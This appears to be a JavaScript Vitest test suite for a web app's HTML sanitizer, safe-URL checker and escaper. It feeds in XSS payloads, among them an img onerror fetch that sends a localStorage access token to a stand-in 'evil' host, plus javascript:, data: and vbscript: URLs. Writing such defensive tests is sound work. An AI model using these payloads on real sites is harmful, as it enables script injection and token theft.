import { describe, it, expect } from 'vitest';
import { sanitizeHtml, safeHttpUrl, escapeHtml } from './sanitize';

function parse(html) {
  const div = document.createElement('div');
  div.innerHTML = html;
  return div;
}

describe('sanitizeHtml', () => {
  it('returns an empty string for null / undefined / empty', () => {
    expect(sanitizeHtml(null)).toBe('');
    expect(sanitizeHtml(undefined)).toBe('');
    expect(sanitizeHtml('')).toBe('');
  });

  it('keeps plain text and allowed inline formatting', () => {
    const out = sanitizeHtml('<p>Crews <b>holding</b> the <em>north</em> flank<br>more</p>');
    expect(out).toContain('<b>holding</b>');
    expect(out).toContain('<em>north</em>');
    expect(out).toContain('<br>');
  });

  it('strips script tags and their content', () => {
    const out = sanitizeHtml('hi<script>window.__pwned = 1</script>there');
    expect(out).not.toMatch(/script/i);
    expect(out).not.toContain('__pwned');
    expect(out).toContain('hi');
    expect(out).toContain('there');
  });

  it('strips event-handler attributes', () => {
    const out = sanitizeHtml('<b onclick="steal()" onmouseover="x()">text</b>');
    expect(out).toBe('<b>text</b>');
  });

  it('removes images (the classic onerror token-theft vector)', () => {
    const out = sanitizeHtml(
      '<img src=x onerror="fetch(`//evil/?t=`+localStorage.skyspy_access_token)">'
    );
    expect(out).not.toMatch(/<img/i);
    expect(out).not.toMatch(/onerror/i);
  });

  it.each(['svg', 'iframe', 'object', 'embed', 'style', 'form', 'input', 'video', 'math'])(
    'removes <%s>',
    (tag) => {
      const out = sanitizeHtml(`before<${tag} onload="x()"></${tag}>after`);
      expect(out.toLowerCase()).not.toContain(`<${tag}`);
    }
  );

  it('drops style, class, id and data attributes', () => {
    const out = sanitizeHtml(
      '<span style="position:fixed;inset:0" class="c" id="i" data-x="1">t</span>'
    );
    expect(out).toBe('<span>t</span>');
  });

  it('keeps http(s) links and forces a safe target/rel', () => {
    const a = parse(
      sanitizeHtml('<a href="https://example.com/report?id=1">source</a>')
    ).querySelector('a');
    expect(a.getAttribute('href')).toBe('https://example.com/report?id=1');
    expect(a.getAttribute('target')).toBe('_blank');
    expect(a.getAttribute('rel')).toBe('noopener noreferrer');
  });

  it.each([
    'javascript:alert(1)',
    'JaVaScRiPt:alert(1)',
    ' javascript:alert(1)',
    'java\tscript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'vbscript:msgbox(1)',
    '//evil.example/x',
    '/relative/path',
  ])('removes the href for %s', (href) => {
    const a = parse(sanitizeHtml(`<a href="${href}">x</a>`)).querySelector('a');
    // Either the anchor lost its href or it was removed entirely — never live.
    expect(a?.getAttribute('href') ?? null).toBeNull();
  });

  it('coerces non-string input', () => {
    expect(sanitizeHtml(42)).toBe('42');
  });
});

describe('safeHttpUrl', () => {
  it('accepts absolute http and https URLs', () => {
    expect(safeHttpUrl('https://www.broadcastify.com/listen/feed/1')).toBe(
      'https://www.broadcastify.com/listen/feed/1'
    );
    expect(safeHttpUrl('http://example.com')).toBe('http://example.com/');
    expect(safeHttpUrl('  https://example.com/a  ')).toBe('https://example.com/a');
  });

  it.each([
    'javascript:alert(1)',
    'JAVASCRIPT:alert(1)',
    'data:text/html,hi',
    'vbscript:x',
    'file:///etc/passwd',
    'ftp://example.com',
    '//example.com',
    '/listen',
    'example.com',
    '',
    'https://',
  ])('rejects %s', (url) => {
    expect(safeHttpUrl(url)).toBeNull();
  });

  it('rejects non-strings', () => {
    expect(safeHttpUrl(null)).toBeNull();
    expect(safeHttpUrl(undefined)).toBeNull();
    expect(safeHttpUrl({ toString: () => 'https://example.com' })).toBeNull();
  });
});

describe('escapeHtml', () => {
  it('escapes the five HTML-significant characters', () => {
    expect(escapeHtml(`<img src=x onerror="a('b')">&`)).toBe(
      '&lt;img src=x onerror=&quot;a(&#39;b&#39;)&quot;&gt;&amp;'
    );
  });

  it('renders inert when assigned to innerHTML', () => {
    const div = parse(`<b>${escapeHtml('<img src=x onerror=alert(1)>')}</b>`);
    expect(div.querySelector('img')).toBeNull();
    expect(div.textContent).toBe('<img src=x onerror=alert(1)>');
  });

  it('handles null, undefined and numbers', () => {
    expect(escapeHtml(null)).toBe('');
    expect(escapeHtml(undefined)).toBe('');
    expect(escapeHtml(0)).toBe('0');
  });
});
